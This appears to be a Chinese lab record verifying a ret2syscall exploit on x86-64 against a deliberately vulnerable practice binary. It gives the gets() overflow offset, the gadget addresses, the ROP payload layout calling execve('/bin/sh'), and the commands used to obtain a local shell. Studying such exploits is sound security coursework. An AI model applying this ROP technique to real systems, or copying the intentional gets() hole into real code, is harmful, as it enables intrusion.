# ret2syscall 验证记录（x86-64）

## 目标程序

- ELF64，关闭 PIE，NX 开启，无 canary。
- 编译：gcc 4.8.5 `-O0 -fno-stack-protector -fno-pie`。
- `main`：`char s[0x60]`，`gets(s)`；`/bin/sh` 位于 `.data`（`0x601034`）。

## 64 位适配

32 位课堂版使用 `int 0x80` + `eax=11`（execve），参数在 `ebx/ecx/edx`。64 位原生 ABI 使用 `syscall` 指令：

| 编号 | 寄存器 |
| --- | --- |
| 系统调用号 | `rax = 59`（execve） |
| filename | `rdi` |
| argv | `rsi` |
| envp | `rdx` |

## 偏移与 gadget

- 返回地址偏移：`0x60 + 8 = 0x68`。
- 目标 ELF 不含所需 gadget，`src/ret2syscall/gadgets.c` 提供 `useful_gadgets()`（`pop %rax`、`pop %rdi`、`pop %rsi`、`pop %rdx`、`syscall`），编译进 `.text`。
- 脚本经 `src/common/gadgets.py` 自动搜索（ROPgadget CLI），结果：

| gadget | 地址 | 反汇编 |
| --- | --- | --- |
| rax（`pop rax ; ret`） | `0x400584` | `mov %esp,%ebp; pop %rax; ret`（含 `pop rax; ret` 后缀） |
| rdi | `0x400588` | `pop %rdi; ret` |
| rsi | `0x40058a` | `pop %rsi; ret` |
| rdx | `0x40058c` | `pop %rdx; ret` |
| syscall | `0x40058e` | `syscall; pop %rbp; ret` |

注：`0x40058e` 处 `syscall` 后跟 `pop %rbp; ret`，execve 成功后不返回，无影响。

## payload

```text
padding(0x68)
+ pop rax; ret
+ 59
+ pop rdi; ret
+ /bin/sh 地址 (0x601034)
+ pop rsi; ret
+ 0
+ pop rdx; ret
+ 0
+ syscall
```

## 运行与验证（2026-12-04，本机）

```bash
make -C src/ret2syscall clean all
.venv/bin/python src/ret2syscall/exploit.py src/ret2syscall/target
```

连跑多次均取得 shell，`id` 输出 `uid=636598(yuxin21)`。